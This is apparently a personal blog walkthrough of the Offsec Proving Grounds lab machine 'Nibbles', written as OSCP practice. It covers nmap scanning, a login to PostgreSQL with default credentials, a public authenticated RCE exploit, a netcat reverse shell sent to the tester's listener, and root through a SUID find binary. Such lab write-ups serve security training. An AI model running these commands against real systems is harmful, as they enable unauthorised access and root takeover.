---
layout: post
title: A walkthrough of Offsec Proving grounds machine Nibbles
by: Raymond Truong
description: A walkthrough of Offsec Proving grounds machine Nibbles
categories: [OSCP, Linux]
tags: [Linux, suid]
---

This was a relatively simple box which took me longer than expected, mostly because I spent most time on port 80, the largest port, when initial access was achieved through port 5437 which ran an instance of PostgreSQL.

## nmap

```bash
PORT     STATE SERVICE    VERSION
21/tcp   open  ftp        vsftpd 3.0.3
22/tcp   open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 10:62:1f:f5:22:de:29:d4:24:96:a7:66:c3:64:b7:10 (RSA)
|   256 c9:15:ff:cd:f3:97:ec:39:13:16:48:38:c5:58:d7:5f (ECDSA)
|_  256 90:7c:a3:44:73:b4:b4:4c:e3:9c:71:d1:87:ba:ca:7b (ED25519)
80/tcp   open  http       Apache httpd 2.4.38 ((Debian))
|_http-title: Enter a title, displayed at the top of the window.
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.38 (Debian)
5437/tcp open  postgresql PostgreSQL DB 11.3 - 11.9
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=debian
| Subject Alternative Name: DNS:debian
| Issuer: commonName=debian
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2020-04-27T15:41:47
| Not valid after:  2030-04-25T15:41:47
| MD5:     b086 6d30 4913 684e 16c1 8348 fc76 fe43
| SHA-1:   cb30 5109 0fc1 14ab 0fb9 8e55 5874 4bb5 ba57 66af
|_SHA-256: f929 f2d5 d90f 3ff7 1775 be79 6143 57e9 50f9 29fe a771 e8c8 2d72 c181 de1f a211
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

## FTP

```bash
ftp $IP
ftp $IP
```
First login: *anonymous:anonymous* Second login: *admin:admin*

![Nibbles_ftp](/assets/img/Nibbles/nibbles_ftp.png)

No dice, so let's move to port 80. I spent a lot of time here as it wasn't the way forward. I enumerated all the directories and found lots of imgage files before finally moving on. For the sake of brevity I've left most of that out. 

```bash
export URL="http://192.168.231.47"
curl -i $URL
```

![Nibbles_curl](/assets/img/Nibbles/nibbles_curl.png)

![Nibbles_homepage](/assets/img/Nibbles/nibbles_homepage.png)

### /page2.html

![Nibbles_page2](/assets/img/Nibbles/nibbles_page2.png)

There were some picture files on the front page I took a look at those but didn't find much interesting.

```bash
exiftool *
```

![Nibbles_pictures_metadata](/assets/img/Nibbles/nibbles_pictures.png)

I fuzzed directories, only interesting thing I found was the readme text file. It showed me it was a real project and that it was unlikely the way forward if I couldn't find a public CVE for it.

![Nibbles_readme](/assets/img/Nibbles/nibbles_readme.png)

## Postgrs port 5437

I looked at how to get in on this at Hackviser. Found that default creds were postgres:postgres which let me in. 

```bash
psql -h $IP -p 5437 -U postgres
```

![Nibbles_postgres](/assets/img/Nibbles/nibbles_postgres.png)

Enumerating the databases, tables and columns there was nothing there except for default data, so instead I decided to look for a public CVE for the version of Postgres that was running.

```bash
searchsploit PostgreSQL
```

![Nibbles_searchsploit](/assets/img/Nibbles/nibbles_searchsploit.png)

There's a python script for an authenticated RCE. Looking at it, it has the default username and password hardcoded in if not provided. Meaning I only have to provide the IP, port and command.

```bash
python3 50847.py -i $IP -p 5437 -c whoami
```

![Nibbles_rce](/assets/img/Nibbles/nibbles_rce.png)

It returns user postgres, meaning that I have achieved RCE. I use the below payload in order to get a reverse reverse shell. 

```bash
python3 50847.py -i $IP -p 5437 -c 'nc -e /bin/bash 192.168.45.239 80'
```

In another terminal

```bash
nc -lvnp 80
```

![Nibbles_reverse_shell](/assets/img/Nibbles/nibbles_reverse_shell.png)

![Nibbles_netcat](/assets/img/Nibbles/nibbles_nc.png)

## As user postgres

I followed standard enumeration, I noticed looking at /etc/passwd below that there was a user named 'wilson' on the box. Seeing this I assumed I would have to find creds and move from his to root.

```bash
cat /etc/passwd
```

![Nibbles_etc](/assets/img/Nibbles/nibbles_etc.png)

Following enumeration and getting to suid's I saw that I was able to execute the find command as root which is what lead to a shell as root user. 

```
find / -type f -perm -04000 -ls 2>/dev/null
```

![Nibbles_suid](/assets/img/Nibbles/nibbles_suid.png)

Checking gtfo.bins I see how to move forward.

```bash
find . -exec /bin/sh -p \; -quit
```

![Nibbles_root](/assets/img/Nibbles/nibbles_root.png)